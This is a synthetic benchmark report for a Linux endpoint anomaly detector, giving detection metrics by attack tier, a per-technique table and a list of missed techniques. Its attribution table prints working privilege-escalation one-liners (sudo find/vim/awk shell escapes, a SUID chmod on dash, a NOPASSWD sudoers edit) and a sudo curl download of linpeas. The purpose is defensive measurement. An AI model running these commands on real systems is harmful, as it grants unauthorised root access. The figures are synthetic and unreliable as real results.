# AI-EDR Linux Benchmark Report (SYNTHETIC)

> **Data Provenance:** `SYNTHETIC`  
> **Active Frozen Bundle:** `synthetic_reference_bundle.json` (SHA-256: `32f12ecab3407285…`)  
> **Evaluated At:** 2026-12-25T20:14:17.086Z  
> **Decision Threshold:** 0.50  
> **Zero-Refit Verified:** YES  
> **Label Leakage Audit:** PASSED (0 leaked keys)

## Held-Out Benign Score Distribution
| Events | Min | Median | P90 | P95 | P99 | Max | % < 0.20 | FPR @ 0.50 |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 257 | 0.0009 | 0.0127 | 0.1690 | 0.4279 | 0.8270 | 0.8686 | 90.7% | 0.0467 |

## Experiment 1: Isolated Commands vs. Sliding Sequence Windows
| Mode | Precision | Recall | F1-Score | FPR | Latency/Ev (ms) |
| --- | --- | --- | --- | --- | --- |
| Isolated (Single Command) | 0.8738 | 0.1875 | 0.3087 | 0.0506 | 0.12 |
| Sliding Window (N=3, Frozen) | 0.9664 | 0.7188 | 0.8244 | 0.0467 | 0.13 |

### Window Size Sensitivity Ablation (N = 3, 4, 5)
| Window Size | Precision | Recall | F1-Score | FPR | Latency/Ev (ms) | Operational Trade-off |
| --- | --- | --- | --- | --- | --- | --- |
| N = 3 | 0.9664 | 0.7188 | 0.8244 | 0.0467 | 0.13 | Low lag; balanced precision & immediate escalation alerts |
| N = 4 | 0.9628 | 0.5938 | 0.7345 | 0.0428 | 0.05 | Wider context carry-over across multi-step chains |
| N = 5 | 0.9633 | 0.6563 | 0.7807 | 0.0467 | 0.05 | Longest memory; may carry anomaly tail into trailing benign commands |

## Experiment 2: Performance Across Attack Complexity Tiers
| Tier | Attacks | Benign Holdout | Precision | Recall | F1-Score | FPR | Mean TTD (cmds) | Mean TTD (sec) |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| Tier 1: Overt Single-Command GTFOBins | 150 | 257 | 0.9259 | 1.0000 | 0.9615 | 0.0467 | 1.0 | 0.00 |
| Tier 2: Multi-Step Chained Sequences | 285 | 257 | 0.9322 | 0.5789 | 0.7143 | 0.0467 | 1.0 | 0.00 |
| Tier 3: Obfuscated / Evasive GTFOBins | 45 | 257 | 0.7143 | 0.6667 | 0.6897 | 0.0467 | 1.0 | 0.00 |

### Per-Technique GTFOBins Breakdown
| Technique | Tier | MITRE ID | Events | Flagged | Recall | Peak Score | Mean Score | Status |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| Sudo GTFOBins (find) Abuse | tier1 | T1548.003 | 15 | 15 | 1.0000 | 0.8409 | 0.8390 | Caught |
| Sudo GTFOBins (vim) Abuse | tier1 | T1548.003 | 15 | 15 | 1.0000 | 0.9541 | 0.9541 | Caught |
| Sudo GTFOBins (awk) Abuse | tier1 | T1548.003 | 15 | 15 | 1.0000 | 0.9434 | 0.9434 | Caught |
| Sudo GTFOBins (python) Abuse | tier1 | T1548.003 | 15 | 15 | 1.0000 | 0.9671 | 0.9671 | Caught |
| SUID Shell Invocation | tier1 | T1548.001 | 15 | 15 | 1.0000 | 0.8275 | 0.8275 | Caught |
| SUID Binary Manipulation | tier1 | T1548.001 | 15 | 15 | 1.0000 | 0.7829 | 0.7829 | Caught |
| Sudoers File Modification | tier1 | T1548.003 | 15 | 15 | 1.0000 | 0.9525 | 0.9525 | Caught |
| Ingress Tool Transfer (curl) | tier1 | T1105 | 15 | 15 | 1.0000 | 0.9918 | 0.9918 | Caught |
| Tar Wildcard Privilege Escalation | tier1 | T1548.003 | 15 | 15 | 1.0000 | 0.8741 | 0.8741 | Caught |
| Cron Job Persistence/Escalation | tier1 | T1053.003 | 15 | 15 | 1.0000 | 0.9394 | 0.9394 | Caught |
| Chained Sequence: Discovery | tier2 | T1033 | 15 | 0 | 0.0000 | 0.2825 | 0.2825 | Missed |
| Chained Sequence: Sudo Enumeration | tier2 | T1548.003 | 15 | 15 | 1.0000 | 0.9711 | 0.9711 | Caught |
| Chained Sequence: Sudo GTFOBins Tar PrivEsc | tier2 | T1548.003 | 15 | 15 | 1.0000 | 0.9045 | 0.9045 | Caught |
| Chained Sequence: Credential Harvesting | tier2 | T1003.008 | 15 | 15 | 1.0000 | 0.9771 | 0.9771 | Caught |
| Chained Sequence: Exfiltration | tier2 | T1048 | 15 | 15 | 1.0000 | 0.9925 | 0.9925 | Caught |
| Chained Sequence: SUID File Search | tier2 | T1083 | 15 | 15 | 1.0000 | 0.8125 | 0.8125 | Caught |
| Chained Sequence: SUID Custom AWK Escalation | tier2 | T1548.001 | 15 | 15 | 1.0000 | 0.9081 | 0.9081 | Caught |
| Chained Sequence: Cron Persistence | tier2 | T1053.003 | 15 | 15 | 1.0000 | 0.9531 | 0.9531 | Caught |
| Chained Sequence: File Permission Modification | tier2 | T1222.002 | 15 | 15 | 1.0000 | 0.9834 | 0.9834 | Caught |
| Chained Sequence: Privilege Recon | tier2 | T1033 | 15 | 15 | 1.0000 | 0.6054 | 0.6054 | Caught |
| Chained Sequence: Domain User Enumeration | tier2 | T1087.002 | 15 | 0 | 0.0000 | 0.3140 | 0.3140 | Missed |
| Chained Sequence: Certutil Payload Transfer | tier2 | T1105 | 15 | 15 | 1.0000 | 0.6145 | 0.6145 | Caught |
| Chained Sequence: LSASS Memory Credential Dumping | tier2 | T1003.001 | 15 | 0 | 0.0000 | 0.4802 | 0.4802 | Missed |
| Chained Sequence: SAM Registry Exfil | tier2 | T1003.002 | 15 | 15 | 1.0000 | 0.7758 | 0.7758 | Caught |
| Chained Sequence: Service Enumeration | tier2 | T1007 | 15 | 0 | 0.0000 | 0.3585 | 0.3585 | Missed |
| Chained Sequence: Service Directory ACL Modification | tier2 | T1222.001 | 15 | 0 | 0.0000 | 0.3756 | 0.3756 | Missed |
| Chained Sequence: BITSAdmin Payload Ingress | tier2 | T1197 | 15 | 0 | 0.0000 | 0.3818 | 0.3818 | Missed |
| Chained Sequence: Service Config BinPath Modification | tier2 | T1543.003 | 15 | 0 | 0.0000 | 0.4596 | 0.4596 | Missed |
| Chained Sequence: Service Restart PrivEsc | tier2 | T1543.003 | 15 | 0 | 0.0000 | 0.1994 | 0.1994 | Missed |
| Bash Hex Escaped Reverse Shell | tier3 | T1059.004 | 15 | 15 | 1.0000 | 0.8324 | 0.8324 | Caught |
| Base64 Piped Shell PrivEsc Execution | tier3 | T1059.004 | 15 | 15 | 1.0000 | 0.9743 | 0.9743 | Caught |
| Subtle Exec Shell Wrapper | tier3 | T1548.001 | 15 | 0 | 0.0000 | 0.1005 | 0.1005 | Missed |

## Experiment 3: Unsupervised vs. Supervised Comparators (Stamp 2022)
| Model Architecture | Precision | Recall | F1-Score | FPR | Evaluation Scope |
| --- | --- | --- | --- | --- | --- |
| Isolation Forest (Unsupervised, Frozen) | 0.9420 | 0.5909 | 0.7263 | 0.0467 | Zero-shot on unseen Tier 2 & Tier 3 (trained benign-only) |
| Random Forest (SMOTE + Balanced) | 1.0000 | 0.4545 | 0.6250 | 0.0000 | Trained on Tier 1 only -> Tested on unseen Tier 2 & Tier 3 |
| Decision Tree (SMOTE + Balanced) | 1.0000 | 0.4545 | 0.6250 | 0.0000 | Trained on Tier 1 only -> Tested on unseen Tier 2 & Tier 3 |

## Experiment 4: Zero-Shot SOC Attribution Audit
| Process | Command Sample | Ground Truth | Verdict | Attributed Technique | MITRE ID | Confidence |
| --- | --- | --- | --- | --- | --- | --- |
| find | `sudo find . -exec /bin/sh -p \; -quit` | Sudo GTFOBins (find) Abuse | Malicious - PrivEsc/LOLBin | GTFOBins Sudo Abuse (find -exec) | T1548.003 | 0.95 |
| vim | `sudo vim -c ':!/bin/sh'` | Sudo GTFOBins (vim) Abuse | Malicious - PrivEsc/LOLBin | GTFOBins Sudo Abuse (vim shell escape) | T1548.003 | 0.95 |
| awk | `sudo awk 'BEGIN {system("/bin/sh")}'` | Sudo GTFOBins (awk) Abuse | Malicious - PrivEsc/LOLBin | GTFOBins Sudo Abuse (awk system call) | T1548.003 | 0.94 |
| python3 | `sudo python3 -c 'import os; os.setuid(0); os.system("/b...` | Sudo GTFOBins (python) Abuse | Malicious - Chained PrivEsc/LOLBin Sequence | Chained Discovery & Privilege Escalation Sequence | T1059 / T1087 | 0.92 |
| bash | `/usr/bin/bash -p -i` | SUID Shell Invocation | Suspicious | Unclassified Behavioral Anomaly | T1059 | 0.75 |
| chmod | `chmod u+s /bin/dash` | SUID Binary Manipulation | Malicious - PrivEsc/LOLBin | SUID Bit Modification (chmod u+s) | T1548.001 | 0.93 |
| echo | `echo 'user ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers` | Sudoers File Modification | Malicious - PrivEsc/LOLBin | Sudoers / Privileged Config Modification | T1548.003 | 0.98 |
| curl | `sudo curl -s http://10.0.0.5:8000/linpeas.sh -o /tmp/li...` | Ingress Tool Transfer (curl) | Malicious - PrivEsc/LOLBin | Privileged Ingress Tool Transfer (sudo curl) | T1105 | 0.94 |

## Honest Limitations & Architectural Boundaries
- **Missed Technique (tier2) — Chained Sequence: Discovery** (peak score 0.2825): All events remained below the calibrated anomaly threshold; retained transparently without score overrides.
- **Missed Technique (tier2) — Chained Sequence: Domain User Enumeration** (peak score 0.3140): All events remained below the calibrated anomaly threshold; retained transparently without score overrides.
- **Missed Technique (tier2) — Chained Sequence: LSASS Memory Credential Dumping** (peak score 0.4802): All events remained below the calibrated anomaly threshold; retained transparently without score overrides.
- **Missed Technique (tier2) — Chained Sequence: Service Enumeration** (peak score 0.3585): All events remained below the calibrated anomaly threshold; retained transparently without score overrides.
- **Missed Technique (tier2) — Chained Sequence: Service Directory ACL Modification** (peak score 0.3756): All events remained below the calibrated anomaly threshold; retained transparently without score overrides.
- **Missed Technique (tier2) — Chained Sequence: BITSAdmin Payload Ingress** (peak score 0.3818): All events remained below the calibrated anomaly threshold; retained transparently without score overrides.
- **Missed Technique (tier2) — Chained Sequence: Service Config BinPath Modification** (peak score 0.4596): All events remained below the calibrated anomaly threshold; retained transparently without score overrides.
- **Missed Technique (tier2) — Chained Sequence: Service Restart PrivEsc** (peak score 0.1994): All events remained below the calibrated anomaly threshold; retained transparently without score overrides.
- **Missed Technique (tier3) — Subtle Exec Shell Wrapper** (peak score 0.1005): All events remained below the calibrated anomaly threshold; retained transparently without score overrides.
